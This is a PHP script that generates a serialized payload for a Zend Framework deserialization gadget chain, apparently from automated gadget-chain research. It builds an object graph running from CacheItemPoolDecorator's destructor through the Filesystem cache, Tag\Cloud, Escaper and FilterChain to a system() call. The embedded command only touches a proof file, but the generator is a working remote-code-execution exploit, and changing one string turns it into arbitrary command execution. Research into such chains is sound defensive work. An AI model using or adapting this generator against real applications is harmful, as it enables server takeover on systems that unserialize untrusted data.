<?php
/**
 * PHP deserialization-chain payload generator
 * project: zendframework  chain: rce-6
 * chain: Zend\Cache\Psr\CacheItemPool\CacheItemPoolDecorator::__destruct → CacheItemPoolDecorator::__destruct -> commit -> save -> storage(Filesystem)::setItem -> putFileContent((string)$value) -> Tag\Cloud::__toString -> Escaper -> FilterChain::filter → exh/tests/rce-6.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-6.php > payload.ser
 */

namespace Zend\Cache\Psr\CacheItemPool {
#[\AllowDynamicProperties]
class CacheItemPoolDecorator {
    public $storage;
    public $deferred;
}

#[\AllowDynamicProperties]
class CacheItem {
    public $key;
    public $value;
    public $isHit;
    public $expiration;
    public $ttl;
    public $tz;
}
}

namespace Zend\Cache\Storage\Adapter {
#[\AllowDynamicProperties]
class Filesystem {
    public $totalSpace;
    public $lastFileSpecId;
    public $lastFileSpec;
    public $events;
    public $eventHandles;
    public $pluginRegistry;
    public $capabilities;
    public $capabilityMarker;
    public $options;
}

#[\AllowDynamicProperties]
class FilesystemOptions {
    public $cacheDir;
    public $clearStatCache;
    public $dirLevel;
    public $dirPermission;
    public $fileLocking;
    public $filePermission;
    public $keyPattern;
    public $namespaceSeparator;
    public $noAtime;
    public $noCtime;
    public $umask;
    public $suffix;
    public $tagSuffix;
    public $__prioritizedProperties__;
    public $adapter;
    public $namespace;
    public $readable;
    public $ttl;
    public $writable;
    public $__strictMode__;
}
}

namespace Zend\Tag {
#[\AllowDynamicProperties]
class Cloud {
    public $cloudDecorator;
    public $tagDecorator;
    public $tags;
    public $decorators;
    public $skipOptions;
}
}

namespace Zend\Tag\Cloud\Decorator {
#[\AllowDynamicProperties]
class HtmlCloud {
    public $htmlTags;
    public $separator;
    public $encoding;
    public $escaper;
    public $skipOptions;
}
}

namespace Zend\Escaper {
#[\AllowDynamicProperties]
class Escaper {
    public $encoding;
    public $htmlSpecialCharsFlags;
    public $htmlAttrMatcher;
    public $jsMatcher;
    public $cssMatcher;
    public $supportedEncodings;
}
}

namespace Zend\Filter {
#[\AllowDynamicProperties]
class FilterChain {
    public $filters;
}
}

namespace Zend\Stdlib {
class PriorityQueue implements \Serializable {
    // Serializable stub: serialize() returns embedded data
    public function serialize(): string { return "a:2:{i:0;a:2:{s:4:\"data\";a:2:{i:0;O:14:\"Zend\\Json\\Expr\":1:{s:13:\"\x00*\x00expression\";s:64:\"touch '/data/phpggc-hunt/projects/zendframework/exh/proof/rce-6'\";}i:1;s:10:\"__toString\";}s:8:\"priority\";i:3;}i:1;a:2:{s:4:\"data\";s:6:\"system\";s:8:\"priority\";i:2;}}"; }
    public function unserialize($data): void {}
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Zend\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred"];
$v2 = (new \ReflectionClass('Zend\\Cache\\Storage\\Adapter\\Filesystem'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00totalSpace", "\x00*\x00lastFileSpecId", "\x00*\x00lastFileSpec", "\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00capabilityMarker", "\x00*\x00options"];
setp($v2, "totalSpace", null);
setp($v2, "lastFileSpecId", "");
setp($v2, "lastFileSpec", "");
setp($v2, "events", null);
setp($v2, "eventHandles", []);
setp($v2, "pluginRegistry", null);
setp($v2, "capabilities", null);
setp($v2, "capabilityMarker", null);
$v11 = (new \ReflectionClass('Zend\\Cache\\Storage\\Adapter\\FilesystemOptions'))->newInstanceWithoutConstructor();
$v11->__props = ["\x00*\x00cacheDir", "\x00*\x00clearStatCache", "\x00*\x00dirLevel", "\x00*\x00dirPermission", "\x00*\x00fileLocking", "\x00*\x00filePermission", "\x00*\x00keyPattern", "\x00*\x00namespaceSeparator", "\x00*\x00noAtime", "\x00*\x00noCtime", "\x00*\x00umask", "\x00*\x00suffix", "\x00*\x00tagSuffix", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00__strictMode__"];
setp($v11, "cacheDir", "/data/phpggc-hunt/projects/zendframework/exh/proof");
setp($v11, "clearStatCache", true);
setp($v11, "dirLevel", 0);
setp($v11, "dirPermission", 448);
setp($v11, "fileLocking", false);
setp($v11, "filePermission", 384);
setp($v11, "keyPattern", "/^[a-z0-9_\\+\\-]*\$/Di");
setp($v11, "namespaceSeparator", "-");
setp($v11, "noAtime", true);
setp($v11, "noCtime", true);
setp($v11, "umask", false);
setp($v11, "suffix", "txt");
setp($v11, "tagSuffix", "tag");
setp($v11, "__prioritizedProperties__", []);
setp($v11, "adapter", null);
setp($v11, "namespace", "../rce-6");
setp($v11, "readable", true);
setp($v11, "ttl", 0);
setp($v11, "writable", true);
setp($v11, "__strictMode__", true);
setp($v2, "options", $v11);
setp($v1, "storage", $v2);
$v33 = (new \ReflectionClass('Zend\\Cache\\Psr\\CacheItemPool\\CacheItem'))->newInstanceWithoutConstructor();
$v33->__props = ["\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00key", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00value", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00isHit", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00expiration", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00ttl", "\x00Zend\\Cache\\Psr\\CacheItemPool\\CacheItem\x00tz"];
setp($v33, "key", "marker");
$v35 = (new \ReflectionClass('Zend\\Tag\\Cloud'))->newInstanceWithoutConstructor();
$v35->__props = ["\x00*\x00cloudDecorator", "\x00*\x00tagDecorator", "\x00*\x00tags", "\x00*\x00decorators", "\x00*\x00skipOptions"];
setp($v35, "cloudDecorator", null);
$v37 = (new \ReflectionClass('Zend\\Tag\\Cloud\\Decorator\\HtmlCloud'))->newInstanceWithoutConstructor();
$v37->__props = ["\x00*\x00htmlTags", "\x00*\x00separator", "\x00*\x00encoding", "\x00*\x00escaper", "\x00*\x00skipOptions"];
setp($v37, "htmlTags", ["h" => ["a" => "!"]]);
setp($v37, "separator", " ");
setp($v37, "encoding", "UTF-8");
$v43 = (new \ReflectionClass('Zend\\Escaper\\Escaper'))->newInstanceWithoutConstructor();
$v43->__props = ["\x00*\x00encoding", "\x00*\x00htmlSpecialCharsFlags", "\x00*\x00htmlAttrMatcher", "\x00*\x00jsMatcher", "\x00*\x00cssMatcher", "\x00*\x00supportedEncodings"];
setp($v43, "encoding", "utf-8");
setp($v43, "htmlSpecialCharsFlags", 11);
$v47 = (new \ReflectionClass('Zend\\Filter\\FilterChain'))->newInstanceWithoutConstructor();
$v47->__props = ["\x00*\x00filters"];
$v48 = new \Zend\Stdlib\PriorityQueue(); // Serializable stub, data embedded in class definition
setp($v47, "filters", $v48);
setp($v43, "htmlAttrMatcher", [0 => $v47, 1 => "filter"]);
$v50 = [];
$v50[0] = $v43;
$v50[1] = "jsMatcher";
setp($v43, "jsMatcher", $v50);
$v53 = [];
$v53[0] = $v43;
$v53[1] = "cssMatcher";
setp($v43, "cssMatcher", $v53);
setp($v43, "supportedEncodings", [0 => "iso-8859-1", 1 => "iso8859-1", 2 => "iso-8859-5", 3 => "iso8859-5", 4 => "iso-8859-15", 5 => "iso8859-15", 6 => "utf-8", 7 => "cp866", 8 => "ibm866", 9 => "866", 10 => "cp1251", 11 => "windows-1251", 12 => "win-1251", 13 => "1251", 14 => "cp1252", 15 => "windows-1252", 16 => "1252", 17 => "koi8-r", 18 => "koi8-ru", 19 => "koi8r", 20 => "big5", 21 => "950", 22 => "gb2312", 23 => "936", 24 => "big5-hkscs", 25 => "shift_jis", 26 => "sjis", 27 => "sjis-win", 28 => "cp932", 29 => "932", 30 => "euc-jp", 31 => "eucjp", 32 => "eucjp-win", 33 => "macroman"]);
setp($v37, "escaper", $v43);
setp($v37, "skipOptions", [0 => "options", 1 => "config"]);
setp($v35, "tagDecorator", $v37);
setp($v35, "tags", [0 => ""]);
setp($v35, "decorators", null);
setp($v35, "skipOptions", [0 => "options", 1 => "config"]);
setp($v33, "value", $v35);
setp($v33, "isHit", true);
setp($v33, "expiration", null);
setp($v33, "ttl", null);
setp($v33, "tz", null);
setp($v1, "deferred", ["marker" => $v33]);

echo hunt_ws($v1);
}
